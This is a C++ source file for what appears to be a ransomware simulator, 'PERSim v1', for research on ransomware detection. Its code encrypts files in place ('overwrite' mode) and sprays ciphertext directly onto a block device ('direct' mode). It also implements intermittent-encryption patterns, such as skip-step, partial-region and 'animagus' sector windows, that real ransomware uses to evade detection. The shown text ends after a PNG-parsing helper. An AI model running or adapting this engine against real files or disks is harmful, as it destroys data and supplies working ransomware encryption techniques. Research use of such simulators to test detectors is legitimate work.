/*
 PERSim v1 — Executor (file & device writes)

 What this binary does
 ---------------------
 • Parses a TOML config and plans byte-range encryption over a dataset.
 • Streams plaintext from sources, encrypts in memory, and WRITES CIPHERTEXT:
     - attack=overwrite : in-place to the original files under input_root.
     - attack=clone     : to pre-copied "cloned-*" files under output_root.
     - attack=direct    : to a block device (O_DIRECT) using the spray pattern.
 • Emits a JSON manifest of planned regions and ciphertext digests.
 • Optionally emits per-chunk audit events (NDJSON), prints perf stats, and can
   also mirror ciphertext to /dev/null for measurement.

 Build deps
 ----------
   wolfSSL (wolfcrypt), toml++ headers, nlohmann/json header.
   C++17 or later.

 Runtime flags (subset)
 ----------------------
   --config <file>     TOML config (persim-config/v1)
   --manifest <path>   Where to write the manifest JSON (default: manifest.json)
   --audit <path>      Per-chunk audit NDJSON (optional)
   --null-sink         Also write ciphertext to /dev/null (perf measurement)
   --stats             Print bytes/time/throughput at the end
   --run-id <str>      Override auto-generated run_id for deterministic runs

 Modes
 -----
   overwrite:
     • Enumerates regular files under input_root.
     • For each selected region, pread() plaintext and pwrite() ciphertext back
       to the SAME file descriptor (in-place).
   clone:
     • Pre-copies every file to output_root as "cloned-<basename>" (plain copy).
     • Reads plaintext from source; writes ciphertext into the cloned targets.
     • Enforces source immutability: compares {size, ino, mtime} before/after.
   direct (spray):
     • Requires pattern=spray and a [direct] table in TOML.
     • Opens the target block device with O_DIRECT (and checks it’s unmounted).
     • Derives non-overlapping bursts; buffers, offsets, and lengths are aligned
       to the device logical sector size. Writes ciphertext directly via pwrite().

 Crypto
 ------
   Ciphers: aes-ctr | aes-cbc | chacha20  (32-byte session key)
   Key file: TOML [key].key_file must point to a BINARY 32-byte file (not hex).
   IV/Nonce derivation per region:
     H = SHA256(run_id || rel_path_utf8 || little_endian(start) || little_endian(end))
     • AES-CTR: IV = H[0..11] || 0x00000000
     • AES-CBC: IV = H[0..15]
     • ChaCha20: nonce12 = H[0..11]
   Ranges are half-open [start, end). For AES-CBC, the region’s tail is shrunk
   down to a multiple of 16 bytes (no padding). When cipher=aes-cbc, chunk_size
   must also be a multiple of 16 (enforced).

 Chunking & Alignment
 --------------------
   • chunk_size defaults to 1 MiB; for AES-CBC, each processed chunk is forced
     to a multiple of 16 bytes.
   • For O_DIRECT (device spray), buffer address, length, and offset are aligned
     to the device logical sector length; for CBC, multiple-of-16 is additionally
     enforced via lcm(16, logical_sector).

 Dataset & traversal
 -------------------
   • dataset.hash_mode=listing (default): SHA-256 over "relpath<TAB>size\n".
   • Hardlink dedupe can be enabled for overwrite.
   • Symlinks are NOT followed by default; only regular files are enumerated.

 Outputs
 -------
   • Manifest JSON: schema="persim-manifest/v1" with run_id, key_fingerprint,
     cipher, dataset_hash, per-file region plans and ciphertext digests.
   • Audit NDJSON (optional): one line per processed chunk with offsets, sizes,
     cipher, IV/nonce, and per-chunk ciphertext digest.
   • /dev/null byte count (optional) and overall perf stats (optional).

 Safety checks
 -------------
   • direct/spray refuses to run if the device or its child partitions appear
     mounted (simple /proc/self/mounts check).
   • clone mode aborts if the source file mutates between open and close.
   • All fatal conditions call die(...), aborting the run per spec.

 Limitations
 -----------
   • No padding mode for AES-CBC (intentional): tail is truncated to 16-byte
     multiple as specified.
   • Sparse hole preservation is not currently implemented for writes.
   • No best-effort recovery/rollback: “abort on any failure” policy.
*/

#include <cstdio>
#include <cstdlib>
#include <cstdint>
#include <cstring>
#include <string>
#include <string_view>
#include <vector>
#include <set>
#include <map>
#include <optional>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <sstream>
#include <chrono>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/random.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <linux/fs.h>      // BLKSSZGET, BLKPBSZGET, BLKGETSIZE64
#include <sys/ioctl.h>
#include <numeric>
#include <memory>

#include <wolfssl/options.h>
#include <wolfssl/wolfcrypt/aes.h>
#include <wolfssl/wolfcrypt/chacha.h>
#include <wolfssl/wolfcrypt/sha256.h>
#include <wolfssl/wolfcrypt/hmac.h>   // HKDF APIs
#include <wolfssl/wolfcrypt/hash.h>   // WC_SHA256 selector

#include "toml++/toml.hpp"
#include "nlohmann/json.hpp"


using json = nlohmann::json;
namespace fs = std::filesystem;

static constexpr size_t PAGE_SIZE_V1  = 4096;
static constexpr size_t BLOCK_SIZE_V1 = 512;
using Steady = std::chrono::steady_clock;

static constexpr uint64_t DEFAULT_CHUNK_SIZE = (1ull << 20); // 1 MiB

struct Args {
    fs::path configPath;
    fs::path manifestPath = "manifest.json";
    std::optional<fs::path> auditPath;
    bool nullSink = false;
    bool stats = false;
    std::optional<std::string> runIdOverride;
    bool skipMetadata = false;
    std::optional<uint64_t> planStartOffset;
};

[[noreturn]] static void die(const std::string& m) {
    std::cerr << "Error: " << m << "\n";
    std::exit(1);
}

static std::string hex(const uint8_t* p, size_t n) {
    static const char* k = "0123456789abcdef";
    std::string s; s.resize(n*2);
    for (size_t i=0;i<n;i++) { s[2*i]=k[p[i]>>4]; s[2*i+1]=k[p[i]&0xF]; }
    return s;
}

static std::string rfc3339_now() {
    using namespace std::chrono;
    auto now = system_clock::now();
    std::time_t t = system_clock::to_time_t(now);
    std::tm tm{};
    gmtime_r(&t, &tm);
    char buf[32] = {0};
    std::strftime(buf, sizeof(buf), "%Y-%m-%dT%H:%M:%SZ", &tm);
    return std::string(buf);
}

static std::array<uint8_t,32> sha256_concat(const std::vector<std::vector<uint8_t>>& parts) {
    wc_Sha256 ctx;
    if (wc_InitSha256(&ctx) != 0) die("wc_InitSha256");
    for (auto& p : parts) if (!p.empty()) wc_Sha256Update(&ctx, p.data(), (word32)p.size());
    std::array<uint8_t,32> out{};
    wc_Sha256Final(&ctx, out.data());
    return out;
}
static std::array<uint8_t,32> sha256_bytes(const std::vector<uint8_t>& data) {
    wc_Sha256 ctx;
    if (wc_InitSha256(&ctx) != 0) die("wc_InitSha256");
    wc_Sha256Update(&ctx, data.data(), (word32)data.size());
    std::array<uint8_t,32> out{};
    wc_Sha256Final(&ctx, out.data());
    return out;
}
static std::array<uint8_t,32> hkdf_sha256(const std::vector<uint8_t>& ikm,
                                          const std::vector<uint8_t>& salt,
                                          const std::vector<uint8_t>& info,
                                          size_t L = 32) {
    std::array<uint8_t,32> out{};
    int rc = wc_HKDF(
        WC_SHA256,
        ikm.data(),  (word32)ikm.size(),
        salt.empty()? nullptr : salt.data(), (word32)salt.size(),
        info.empty()? nullptr : info.data(),  (word32)info.size(),
        out.data(),  (word32)L
    );
    if (rc != 0) die("HKDF failed");
    return out;
}

static std::string to_utf8(const fs::path& p) { return p.generic_string(); }

static std::vector<uint8_t> getrandom_bytes(size_t n) {
    std::vector<uint8_t> b(n);
    ssize_t got = getrandom(b.data(), b.size(), 0);
    if (got != (ssize_t)n) die("getrandom failed");
    return b;
}

// ---------------- Config ----------------

struct Config {
    std::string schema;
    std::string attack;   // overwrite | clone | direct
    std::string pattern;  // full|fast|skipstep|smart|animagus|spray
    std::string cipher;   // aes-cbc|aes-ctr|chacha20
    fs::path input_root;  // for overwrite/clone
    std::optional<fs::path> output_root; // for clone
    size_t chunk_size = 1<<20;
    int page_size = (int)PAGE_SIZE_V1;
    int block_size = (int)BLOCK_SIZE_V1;
    uint64_t plan_start_offset = 0;
    bool skip_metadata = false;
  
    // key
    std::optional<fs::path> key_file;

    // pattern params
    std::optional<uint64_t> bytes;
    std::optional<uint64_t> skip;
    std::optional<int> frac;           // smart
    std::optional<int> animagus_frac;  // animagus

    // traversal
    bool follow_symlinks=false;
    int  max_depth=-1;
    std::vector<std::string> exclude_glob;
    std::vector<std::string> exclude_dir;
    bool dedupe_hardlinks=true; // only effective in overwrite
    bool preserve_sparse=false;

    // dataset
    std::string dataset_hash_mode = "listing"; // or content

    // direct
    struct Direct {
        fs::path input_dir;
        fs::path device;
        uint64_t bursts=0;
        uint64_t spray_bytes=0;
        uint64_t range_start_block=0;
        uint64_t range_end_block=0; // exclusive
    };
    std::optional<Direct> direct;

    // computed/derived
    std::string run_id;
    std::array<uint8_t,32> key;
    std::string key_fingerprint_hex;
    std::string dataset_hash_hex;
};

static fs::path resolve_relative(const fs::path& baseFile, const std::string& s) {
    auto expand = [](const std::string& in)->std::string {
        std::string out;
        for (size_t i=0;i<in.size();) {
            if (in[i]=='$' && i+1<in.size() && in[i+1]=='{') {
                size_t j = in.find('}', i+2);
                if (j==std::string::npos) die("Unclosed ${ in path");
                std::string var = in.substr(i+2, j-(i+2));
                const char* v = std::getenv(var.c_str());
                if (!v) die("Unknown env var in path: " + var);
                out += v; i = j+1;
            } else { out += in[i++]; }
        }
        return out;
    };
    fs::path p = expand(s);
    if (p.is_relative())
        p = fs::absolute(baseFile.parent_path() / p);
    return fs::weakly_canonical(p);
}

// ---------- load_config ----------
static Config load_config(const fs::path& tomlPath) {
    Config c;
    auto tbl = toml::parse_file(tomlPath.string());

    c.schema  = tbl["schema"].value_or(std::string{});
    if (c.schema != "persim-config/v1") die("schema must be persim-config/v1");

    c.attack  = tbl["attack"].value_or(std::string{});
    c.pattern = tbl["pattern"].value_or(std::string{});
    c.cipher  = tbl["cipher"].value_or(std::string{});
    if (c.attack.empty()||c.pattern.empty()||c.cipher.empty())
        die("attack/pattern/cipher required");

    // Common inputs for file modes
    if (c.attack=="overwrite" || c.attack=="clone") {
        auto inp = tbl["input_root"].value_or(std::string{});
        if (inp.empty()) die("input_root required for overwrite/clone");
        c.input_root = resolve_relative(tomlPath, inp);
        if (c.attack=="clone") {
            auto outp = tbl["output_root"].value_or(std::string{});
            if (outp.empty()) die("output_root required for clone");
            c.output_root = resolve_relative(tomlPath, outp);
        }
    } else if (c.attack=="direct") {
        if (c.pattern != "spray") die("direct attack requires pattern=spray");

        auto direct = tbl["direct"].as_table();
        if (!direct) die("[direct] table required for attack=direct");

        std::string in_dir = (*direct)["input_dir"].value_or(std::string{});
        std::string dev    = (*direct)["device"].value_or(std::string{});
        if (in_dir.empty()) die("[direct].input_dir required");
        if (dev.empty())    die("[direct].device required");

        Config::Direct d;
        d.input_dir = resolve_relative(tomlPath, in_dir);
        d.device    = resolve_relative(tomlPath, dev);

        auto spray = (*direct)["spray"].as_table();
        if (!spray) die("[direct.spray] table required");

        d.bursts            = (*spray)["bursts"].value_or<uint64_t>(0);
        d.spray_bytes       = (*spray)["bytes"].value_or<uint64_t>(0);
        d.range_start_block = (*spray)["range_start_block"].value_or<uint64_t>(0);
        d.range_end_block   = (*spray)["range_end_block"].value_or<uint64_t>(0);

        if (d.bursts==0)                 die("[direct.spray].bursts must be > 0");
        if (d.spray_bytes==0)            die("[direct.spray].bytes must be > 0");
        if (d.range_end_block<=d.range_start_block)
            die("[direct.spray] range_end_block must be > range_start_block");

        c.direct = d;
    } else {
        die("unknown attack value: " + c.attack);
    }

    // Chunk size (optional)
    c.chunk_size = tbl["chunk_size"].value_or(DEFAULT_CHUNK_SIZE);
    if (c.chunk_size < 16*1024 || c.chunk_size > 64ull*1024*1024) die("chunk_size out of bounds");

    if (c.cipher == "aes-cbc" && (c.chunk_size % 16) != 0)
    die("chunk_size must be a multiple of 16 when cipher=aes-cbc");
    
    // Key (optional)
    if (auto keytbl = tbl["key"].as_table()) {
        if (auto kf = (*keytbl)["key_file"].value<std::string>())
            c.key_file = resolve_relative(tomlPath, *kf);
    }

    // Pattern params (optional depending on pattern)
    if (auto p = tbl["params"].as_table()) {
        if (c.pattern=="fast" || c.pattern=="skipstep" || c.pattern=="smart")
            if (auto v = (*p)["bytes"].value<uint64_t>()) c.bytes = *v;
        if (c.pattern=="skipstep")
            if (auto v = (*p)["skip"].value<uint64_t>()) c.skip = *v;
        if (c.pattern=="smart")
            if (auto v = (*p)["frac"].value<int>()) c.frac = *v;
        if (c.pattern=="animagus")
            if (auto v = (*p)["animagus_frac"].value<int>()) c.animagus_frac = *v;
        // Optional: enable metadata skipping from TOML
        c.skip_metadata = (*p)["skip_metadata"].value_or(false);
	// Optional global per-file start offset (bytes)
        if (auto v = (*p)["start_offset"].value<uint64_t>()) {
            c.plan_start_offset = *v;
        } else if (auto s = (*p)["start_offset"].value<std::string>()) {
            // Parsed later by CLI parser helper reused here; defined below
            // We'll parse only if present as string
            auto parse_sz = [](const std::string& in)->uint64_t {
                std::string t; t.reserve(in.size());
                for (char ch : in) t.push_back(std::tolower((unsigned char)ch));
                auto trim = [](std::string& x){ 
                    auto issp=[](char c){return c==' '||c=='\t'||c=='\n'||c=='\r';};
                    while(!x.empty()&&issp(x.front())) x.erase(x.begin());
                    while(!x.empty()&&issp(x.back())) x.pop_back();
                };
                trim(t);
                // split number + suffix
                size_t i=0; while (i<t.size() && (std::isdigit((unsigned char)t[i])||t[i]=='.')) i++;
                double num = std::stod(t.substr(0,i));
                std::string suf = t.substr(i);
                uint64_t mul = 1;
                if (suf=="" || suf=="b") mul=1;
                else if (suf=="k"||suf=="kb") mul=1000ull;
                else if (suf=="m"||suf=="mb") mul=1000ull*1000;
                else if (suf=="g"||suf=="gb") mul=1000ull*1000*1000;
                else if (suf=="t"||suf=="tb") mul=1000ull*1000*1000*1000;
                else if (suf=="kib") mul=1024ull;
                else if (suf=="mib") mul=1024ull*1024;
                else if (suf=="gib") mul=1024ull*1024*1024;
                else if (suf=="tib") mul=1024ull*1024*1024*1024;
                else die("unknown size suffix for params.start_offset: " + suf);
                long double v = num * (long double)mul;
                if (v < 0.0L) die("negative params.start_offset");
                if (v > (long double)std::numeric_limits<uint64_t>::max()) die("params.start_offset too large");
                return (uint64_t)v;
            };
            c.plan_start_offset = parse_sz(*s);
        }
    }

    // Validate required params for chosen pattern (file modes)
    if (c.attack!="direct") {
        if (c.pattern=="fast" || c.pattern=="skipstep" || c.pattern=="smart") {
            if (!c.bytes) die("params.bytes required for pattern fast/skipstep/smart");
        }
        if (c.pattern=="skipstep" && !c.skip) die("params.skip required for pattern skipstep");
        if (c.pattern=="smart" && !c.frac) die("params.frac required for pattern smart");
        if (c.pattern=="animagus" && !c.animagus_frac) die("params.animagus_frac required for pattern animagus");
    }

    // Traversal (all optional)
    if (auto tr = tbl["traversal"].as_table()) {
        c.follow_symlinks  = (*tr)["follow_symlinks"].value_or(false);
        c.max_depth        = (*tr)["max_depth"].value_or(-1);
        if (auto arr = (*tr)["exclude_glob"].as_array())
            for (auto& v: *arr) if (auto s=v.value<std::string>()) c.exclude_glob.push_back(*s);
        if (auto arr = (*tr)["exclude_dir"].as_array())
            for (auto& v: *arr) if (auto s=v.value<std::string>()) c.exclude_dir.push_back(*s);
        c.dedupe_hardlinks = (*tr)["dedupe_hardlinks"].value_or(true);
        c.preserve_sparse  = (*tr)["preserve_sparse"].value_or(false);
    }

    // Dataset (optional)
    if (auto ds = tbl["dataset"].as_table()) {
        c.dataset_hash_mode = (*ds)["hash_mode"].value_or(std::string("listing"));
        if (c.dataset_hash_mode!="listing" && c.dataset_hash_mode!="content")
            die("dataset.hash_mode must be listing or content");
    }

    return c;
}

// ------------ CLI size parser (for --start-offset) ------------
static uint64_t parse_size_bytes_cli(const std::string& in) {
    std::string t; t.reserve(in.size());
    for (char ch : in) t.push_back(std::tolower((unsigned char)ch));
    auto issp=[](char c){return c==' '||c=='\t'||c=='\n'||c=='\r';};
    auto l=t; while(!l.empty()&&issp(l.front())) l.erase(l.begin());
    while(!l.empty()&&issp(l.back())) l.pop_back();
    if (l.empty()) die("empty --start-offset");
    size_t i=0; while (i<l.size() && (std::isdigit((unsigned char)l[i])||l[i]=='.')) i++;
    double num = std::stod(l.substr(0,i));
    std::string suf = l.substr(i);
    uint64_t mul=1;
    if (suf=="" || suf=="b") mul=1;
    else if (suf=="k"||suf=="kb") mul=1000ull;
    else if (suf=="m"||suf=="mb") mul=1000ull*1000;
    else if (suf=="g"||suf=="gb") mul=1000ull*1000*1000;
    else if (suf=="t"||suf=="tb") mul=1000ull*1000*1000*1000;
    else if (suf=="kib") mul=1024ull;
    else if (suf=="mib") mul=1024ull*1024;
    else if (suf=="gib") mul=1024ull*1024*1024;
    else if (suf=="tib") mul=1024ull*1024*1024*1024;
    else die("unknown size suffix for --start-offset");
    long double v = num * (long double)mul;
    if (v < 0.0L) die("negative --start-offset");
    if (v > (long double)std::numeric_limits<uint64_t>::max()) die("--start-offset too large");
    return (uint64_t)v;
}

// ---------- dataset enumeration & hash ----------

struct FileEntry {
    fs::path absPath;
    std::string relUtf8; // relative to input_root
    uint64_t size=0;
    dev_t dev=0;
    ino_t ino=0;
};

static bool is_regular_no_symlink(const fs::directory_entry& de) {
    std::error_code ec;
    if (fs::is_symlink(de.symlink_status(ec))) return false;
    return fs::is_regular_file(de.status(ec));
}

static std::vector<FileEntry> enumerate_files(const fs::path& root, const Config& cfg) {
    std::vector<FileEntry> out;
    std::error_code ec;
    if (!fs::exists(root, ec)) die("input root not found: " + root.string());
    for (fs::recursive_directory_iterator it(root, fs::directory_options::skip_permission_denied), end; it!=end; ++it) {
        const auto& de = *it;
        if (!is_regular_no_symlink(de)) continue;
        auto rel = fs::relative(de.path(), root, ec);
        std::string relUtf8 = to_utf8(rel);
        auto base = de.path().filename().string();
        if (base.rfind("cloned-", 0) == 0) continue;
        if (cfg.max_depth>=0 && it.depth() > cfg.max_depth) { it.disable_recursion_pending(); continue; }
        struct stat st{};
        if (lstat(de.path().c_str(), &st)!=0) die("lstat failed: " + de.path().string());
        out.push_back(FileEntry{ fs::weakly_canonical(de.path()), relUtf8, (uint64_t)st.st_size, st.st_dev, st.st_ino });
    }
    std::sort(out.begin(), out.end(), [](const FileEntry& a, const FileEntry& b){ return a.relUtf8 < b.relUtf8; });

    if (cfg.attack=="overwrite" && cfg.dedupe_hardlinks) {
        std::unordered_set<uint64_t> seen; seen.reserve(out.size());
        auto key = [](dev_t d, ino_t i)->uint64_t { return (uint64_t)d ^ ( (uint64_t)i<<32 ); };
        std::vector<FileEntry> dedup; dedup.reserve(out.size());
        for (auto& e: out) {
            uint64_t k = key(e.dev, e.ino);
            if (seen.insert(k).second) dedup.push_back(e);
        }
        out.swap(dedup);
    }
    return out;
}

static std::string dataset_hash_listing(const std::vector<FileEntry>& entries) {
    wc_Sha256 ctx; if (wc_InitSha256(&ctx)!=0) die("InitSha256");
    for (auto& e: entries) {
        std::string line = e.relUtf8 + "\t" + std::to_string(e.size) + "\n";
        wc_Sha256Update(&ctx, (const byte*)line.data(), (word32)line.size());
    }
    std::array<uint8_t,32> out{}; wc_Sha256Final(&ctx, out.data());
    return hex(out.data(), out.size());
}

// ---------- run_id, key, PRNG ----------

static std::string make_run_id_autogen() {
    auto rnd = getrandom_bytes(32);
    return rfc3339_now() + "#" + hex(rnd.data(), rnd.size());
}

struct PRNG {
    std::array<uint8_t,32> key; // HKDF(run_id)
    std::vector<uint8_t> bytes(const std::string& run_id, const std::string& label, size_t n) const {
        auto h = sha256_concat({
            std::vector<uint8_t>(run_id.begin(), run_id.end()),
            std::vector<uint8_t>({'|'}),
            std::vector<uint8_t>(label.begin(), label.end())
        });
        uint8_t nonce[12]; std::memcpy(nonce, h.data(), 12);
        std::vector<uint8_t> out(n, 0);
        ChaCha ctx;
        if (wc_Chacha_SetKey(&ctx, key.data(), (word32)key.size())!=0) die("Chacha_SetKey");
        if (wc_Chacha_SetIV(&ctx, nonce, 0)!=0) die("Chacha_SetIV");
        if (wc_Chacha_Process(&ctx, out.data(), out.data(), (word32)n)!=0) die("Chacha_Process");
        return out;
    }
    uint64_t uniform(const std::string& run_id, const std::string& label, uint64_t m) const {
        if (m==0) return 0;
        auto b = bytes(run_id, label, 8);
        uint64_t x = 0; for (int i=0;i<8;i++) x |= (uint64_t)b[i] << (8*i);
        return x % m;
    }
};

static PRNG make_prng(const std::string& run_id) {
    std::vector<uint8_t> ikm(run_id.begin(), run_id.end());
    auto key = hkdf_sha256(ikm, {}, std::vector<uint8_t>({'p','e','r','s','i','m','/','p','r','n','g',':','v','1'}), 32);
    PRNG p; p.key = key; return p;
}

static std::array<uint8_t,32> derive_ctx_H(const std::string& run_id,
                                           const std::string& pathUtf8,
                                           uint64_t start, uint64_t end) {
    std::vector<uint8_t> leStart(8), leEnd(8);
    for (int i=0;i<8;i++){ leStart[i]=(uint8_t)((start>>(8*i))&0xFF); leEnd[i]=(uint8_t)((end>>(8*i))&0xFF); }
    return sha256_concat({
        std::vector<uint8_t>(run_id.begin(), run_id.end()),
        std::vector<uint8_t>(pathUtf8.begin(), pathUtf8.end()),
        leStart, leEnd
    });
}

// ---------- Encryption contexts (wolfCrypt) ----------

struct AesCtrCtx {
    Aes ctx; uint8_t iv[16]; bool init_ok=false;
    void init(const uint8_t* key32, const uint8_t* nonce12) {
        std::memset(iv, 0, 16); std::memcpy(iv, nonce12, 12);
        if (wc_AesInit(&ctx, NULL, INVALID_DEVID)!=0) die("AesInit");
        if (wc_AesSetKey(&ctx, key32, 32, iv, AES_ENCRYPTION)!=0) die("AesSetKey");
        init_ok=true;
    }
    void process(uint8_t* dst, const uint8_t* src, size_t n) {
        if(!init_ok) die("AES-CTR not init");
        if (wc_AesCtrEncrypt(&ctx, dst, src, (word32)n)!=0) die("AesCtrEncrypt");
    }
};
struct AesCbcCtx {
    Aes ctx; uint8_t iv[16]; bool init_ok=false;
    void init(const uint8_t* key32, const uint8_t* iv16) {
        std::memcpy(iv, iv16, 16);
        if (wc_AesInit(&ctx, NULL, INVALID_DEVID)!=0) die("AesInit");
        if (wc_AesSetKey(&ctx, key32, 32, iv, AES_ENCRYPTION)!=0) die("AesSetKey");
        init_ok=true;
    }
    void process(uint8_t* dst, const uint8_t* src, size_t n) {
        if(!init_ok) die("AES-CBC not init");
        if (n % 16 != 0) die("CBC input not multiple of 16 (should be shrunk)");
        if (wc_AesCbcEncrypt(&ctx, dst, src, (word32)n)!=0) die("AesCbcEncrypt");
    }
};
struct ChaChaCtx {
    ChaCha ctx; bool init_ok=false;
    void init(const uint8_t* key32, const uint8_t* nonce12) {
        if (wc_Chacha_SetKey(&ctx, key32, 32)!=0) die("Chacha_SetKey");
        if (wc_Chacha_SetIV(&ctx, nonce12, 0)!=0) die("Chacha_SetIV");
        init_ok=true;
    }
    void process(uint8_t* dst, const uint8_t* src, size_t n) {
        if(!init_ok) die("ChaCha not init");
        if (wc_Chacha_Process(&ctx, dst, src, (word32)n)!=0) die("Chacha_Process");
    }
};

enum class CipherKind { AES_CTR, AES_CBC, CHACHA20 };
static CipherKind parse_cipher(const std::string& s) {
    if (s=="aes-ctr") return CipherKind::AES_CTR;
    if (s=="aes-cbc") return CipherKind::AES_CBC;
    if (s=="chacha20") return CipherKind::CHACHA20;
    die("unknown cipher");
    return CipherKind::AES_CTR;
}

// ---------- Digest helper ----------

struct Digest {
    wc_Sha256 ctx; bool inited=false;
    void init(){ if (wc_InitSha256(&ctx)!=0) die("InitSha256"); inited=true; }
    void update(const uint8_t* p, size_t n){ wc_Sha256Update(&ctx, p, (word32)n); }
    std::string finalHex(){ std::array<uint8_t,32> out{}; wc_Sha256Final(&ctx, out.data()); return hex(out.data(), out.size()); }
    static std::string once(const uint8_t* p, size_t n){ Digest d; d.init(); d.update(p,n); return d.finalHex(); }
};

// ---------- Stats (optional) ----------
struct Stats { bool enabled=false; uint64_t total_bytes=0; Steady::time_point t0; };

// ---------- Audit NDJSON (optional) ----------

struct Audit {
    bool enabled=false;
    std::ofstream out;
    void open(const fs::path& p) {
        fs::create_directories(p.parent_path());
        out.open(p, std::ios::out | std::ios::trunc);
        if (!out) die("cannot open --audit file: " + p.string());
        enabled = true;
    }
    void log(const json& j) {
        if (!enabled) return;
        out << j.dump() << "\n";
        out.flush();
    }
};

// ---------- /dev/null sink (optional) ----------

struct NullSink {
    bool enabled=false;
    int fd=-1;
    uint64_t bytes=0;

    void open() {
        fd = ::open("/dev/null", O_WRONLY | O_CLOEXEC);
        if (fd < 0) die("open /dev/null failed");
        enabled = true;
    }
    void write_all(const uint8_t* p, size_t n) {
        if (!enabled) return;
        size_t off = 0;
        while (off < n) {
            ssize_t w = ::write(fd, p + off, n - off);
            if (w < 0) {
                if (errno == EINTR) continue;
                die("write to /dev/null failed");
            }
            off += (size_t)w;
            bytes += (uint64_t)w;
        }
    }
    ~NullSink() { if (fd >= 0) ::close(fd); }
};

// ---------- Safe path-FD open (O_PATH only) ----------
/*
static int open_pathfd_strict(const fs::path& p) {
#ifndef O_PATH
    (void)p;
    die("This build requires O_PATH support to expose non-writable path FDs safely.");
    return -1;
#else
    int fd = open(p.c_str(), O_PATH | O_CLOEXEC | O_NOFOLLOW);
    if (fd < 0) die("open(O_PATH) failed for: " + p.string());
    return fd;
#endif
}
*/

// ---------- Region planning ----------

struct Region { uint64_t start=0, end=0; }; // half-open

static std::vector<Region> plan_full(uint64_t size, uint64_t startOff) {
    uint64_t s = std::min<uint64_t>(startOff, size);
    if (s >= size) return {};
    return { Region{s, size} };
}
static std::vector<Region> plan_fast(uint64_t size, uint64_t N, uint64_t startOff) {
    uint64_t s = std::min<uint64_t>(startOff, size);
    if (s >= size) return {};
    return { Region{s, std::min<uint64_t>(size, s+N)} };
}
static std::vector<Region> plan_skipstep(uint64_t size, uint64_t N, uint64_t S, uint64_t startOff) {
    std::vector<Region> regs; uint64_t off=0;
    off = std::min<uint64_t>(startOff, size);
    while (off < size) { uint64_t end = std::min<uint64_t>(size, off+N); regs.push_back(Region{off, end}); off += N + S; }
    return regs;
}
static std::vector<Region> plan_smart(uint64_t size, uint64_t N, int P, uint64_t startOff) {
    std::vector<Region> regs;
    uint64_t s = std::min<uint64_t>(startOff, size);
    if (s >= size) return regs;
    regs.push_back(Region{s, std::min<uint64_t>(size, s+N)});
    if (s+N >= size) return regs;
    uint64_t remStart = s + N, rem = size - remStart;
    uint64_t base = rem / 10, extra = rem % 10;
    uint64_t cur = remStart;
    for (int i=0;i<10;i++) {
        uint64_t segLen = base + (i < (int)extra ? 1 : 0);
        uint64_t enc = (segLen * (uint64_t)P) / 100;
        regs.push_back(Region{cur, cur + enc});
        cur += segLen;
    }
    return regs;
}
static std::vector<Region> plan_animagus(uint64_t size, int F, const PRNG& prng,
                                         const std::string& run_id,
                                         const std::string& fileLabel,
                                         uint64_t startOff) {
    std::vector<Region> regs;
    const int blocksPerPage = PAGE_SIZE_V1 / BLOCK_SIZE_V1; // 8
    int winBlocks = (blocksPerPage * F) / 100; // floor
    if (winBlocks <= 0) return regs;
    int maxStart = blocksPerPage - winBlocks; if (maxStart < 0) return regs;
    uint64_t p0 = std::min<uint64_t>(size / PAGE_SIZE_V1, startOff / PAGE_SIZE_V1);
    uint64_t pages = size / PAGE_SIZE_V1; // ignore final partial page
    for (uint64_t p=p0; p<pages; ++p) {
        uint64_t choice = prng.uniform(run_id, fileLabel, (uint64_t)maxStart + 1);
        uint64_t start = p*PAGE_SIZE_V1 + choice*BLOCK_SIZE_V1;
        uint64_t end   = start + (uint64_t)winBlocks * BLOCK_SIZE_V1;
        if (end <= startOff) continue; // entirely before skip range
        if (start < startOff) start = startOff;	
        regs.push_back(Region{start, end});
    }
    return regs;
}

// ---------- Region helpers ----------
static std::vector<Region> intersect_regions(const std::vector<Region>& regs,
                                             const std::vector<Region>& windows) {
    std::vector<Region> out;
    size_t i=0, j=0;
    auto A = regs, B = windows;
    std::sort(A.begin(), A.end(), [](auto&a,auto&b){return a.start<b.start;});
    std::sort(B.begin(), B.end(), [](auto&a,auto&b){return a.start<b.start;});
    while (i<A.size() && j<B.size()) {
        uint64_t s = std::max<uint64_t>(A[i].start, B[j].start);
        uint64_t e = std::min<uint64_t>(A[i].end,   B[j].end);
        if (e>s) out.push_back({s,e});
        if (A[i].end < B[j].end) i++; else j++;
    }
    return out;
}
static inline std::string lower_ext(const std::string& name) {
    auto p = name.find_last_of('.');
    std::string e = (p==std::string::npos)? "" : name.substr(p+1);
    for (auto& c: e) c = (char)std::tolower((unsigned char)c);
    return e;
}
static void pread_exact(int fd, void* buf, size_t n, off_t off) {
    uint8_t* p = static_cast<uint8_t*>(buf);
    size_t got = 0;
    while (got < n) {
        ssize_t r = ::pread(fd, p + got, n - got, off + (off_t)got);
        if (r < 0) { if (errno == EINTR) continue; die("pread failed"); }
        if (r == 0) die("short pread");
        got += (size_t)r;
    }
}
static std::vector<uint8_t> pread_all_into_vec(int fd, uint64_t size) {
    std::vector<uint8_t> buf(size);
    uint64_t off=0;
    while (off<size) {
        size_t n = (size_t)std::min<uint64_t>(1<<20, size-off);
        pread_exact(fd, buf.data()+off, n, (off_t)off);
        off += n;
    }
    return buf;
}
static inline uint32_t be32(const uint8_t* p){ return (uint32_t)p[0]<<24 | (uint32_t)p[1]<<16 | (uint32_t)p[2]<<8 | (uint32_t)p[3]; }
static inline uint16_t le16(const uint8_t* p){ return (uint16_t)p[0] | ((uint16_t)p[1]<<8); }
static inline uint32_t le32(const uint8_t* p){ return (uint32_t)p[0] | ((uint32_t)p[1]<<8) | ((uint32_t)p[2]<<16) | ((uint32_t)p[3]<<24); }

// ---------- PNG: IDAT windows ----------
static std::vector<Region> png_windows(int fd, uint64_t size) {
    std::vector<Region> out; if (size<8) return out;
    std::vector<uint8_t> b = pread_all_into_vec(fd, size);
    static const uint8_t sig[8]={137,80,78,71,13,10,26,10};
    if (std::memcmp(b.data(), sig, 8)!=0) return out;
    uint64_t pos=8;
    while (pos+12<=size) {
        uint32_t len = be32(&b[pos]); pos+=4;
        if (pos+4>size) break;
        std::string typ((char*)&b[pos], (char*)&b[pos]+4); pos+=4;
        uint64_t dataStart = pos;
        uint64_t dataEnd = pos + len;
        if (dataEnd>size) break;
        if (typ=="IDAT") out.push_back({dataStart, dataEnd});
        pos = dataEnd + 4; // skip CRC
    }
    return out;
}

